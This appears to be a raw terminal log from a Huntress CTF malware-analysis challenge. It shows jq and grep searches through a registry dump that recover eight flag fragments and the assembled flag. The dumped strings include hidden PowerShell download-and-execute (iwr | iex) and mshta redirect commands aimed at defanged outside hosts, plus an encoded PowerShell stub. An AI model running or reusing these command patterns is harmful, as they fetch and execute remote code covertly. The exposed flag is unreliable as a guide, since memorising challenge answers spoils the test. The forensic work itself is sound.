flag: flag{47cb5cd46d7bb34a0d9c315a99bb58de}

powershell -nop -w hidden -c iwr http://cdn.update-catalog[.]com/agent?v=1 -UseBasicParsing|iex ; # flag_value_1_of_8-47cb

CHUNK: 5cd4  occurrences: 1
  PATH: root[2371]/values[0]/value
    cmd /c start /min mshta about:<script>location='http://telemetry.sync-live[.]net/bootstrap?stage=init&note=hash-value-2-8_5cd4'</script>


CHUNK: 6d7b  occurrences: 1
  PATH: root[576]/values[0]/value
    http://auth.live-sync[.]net/login?session=chunk+3of8:6d7b


CHUNK: b34a  occurrences: 1
  PATH: root[2017]/values[0]/value
    powershell.exe -e JABNAE0A; ## piece:4/8-b34a

                                                                                                                                                                                                                                            
┌──(venv)─(kali㉿kali)-[~/Desktop/huntressctf/malware_analysis/beyblade]
└─$ jq -r '.. | strings? // empty' output.json | nl -ba | egrep -ni -C3 'fragment' | sed -n '1,200p'
12323- 12323    \Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths
12324- 12324    2025-09-27T19:16:53.849940+00:00
12325- 12325    url2
12326: 12326    C:\Users\Public\fragment-5_of_8-0d9c
12327- 12327    REG_SZ
12328- 12328    url1
12329- 12329    C:\

┌──(venv)─(kali㉿kali)-[~/Desktop/huntressctf/malware_analysis/beyblade]
└─$ jq -r '.. | strings? // empty' output.json | nl -ba | egrep -ni -C3 '6/8' | sed -n '1,200p'
4910-  4910     \Software\Microsoft\Windows\CurrentVersion\App Paths\wmiprvse.exe
4911-  4911     2025-09-27T19:16:23.425936+00:00
4912-  4912     (default)
4913:  4913     C:\Windows\System32\wmiprvse.exe /k netsvcs -tag shard(6/8)-315a
4914-  4914     REG_SZ
4915-  4915     wt.exe
4916-  4916     \Software\Microsoft\Windows\CurrentVersion\App Paths\wt.exe
                                                                              
                                                                                                                

CHUNK: 99bb  occurrences: 1
  PATH: root[2605]/values[0]/value
    Microsoft Management Console - component#7of8-99bb

┌──(venv)─(kali㉿kali)-[~/Desktop/huntressctf/malware_analysis/beyblade]
└─$ jq -r '.. | strings? // empty' output.json | nl -ba | egrep -ni -C3 'hint' | sed -n '1,200p'
4760-  4760     fileshare.local
4761-  4761     \Software\Microsoft\Terminal Server Client\Servers\fileshare.local
4762-  4762     2025-09-27T19:16:23.658958+00:00
4763:  4763     UsernameHint
4764-  4764     administrator|segment-8-of-8=58de
4765-  4765     REG_SZ
4766-  4766     Servers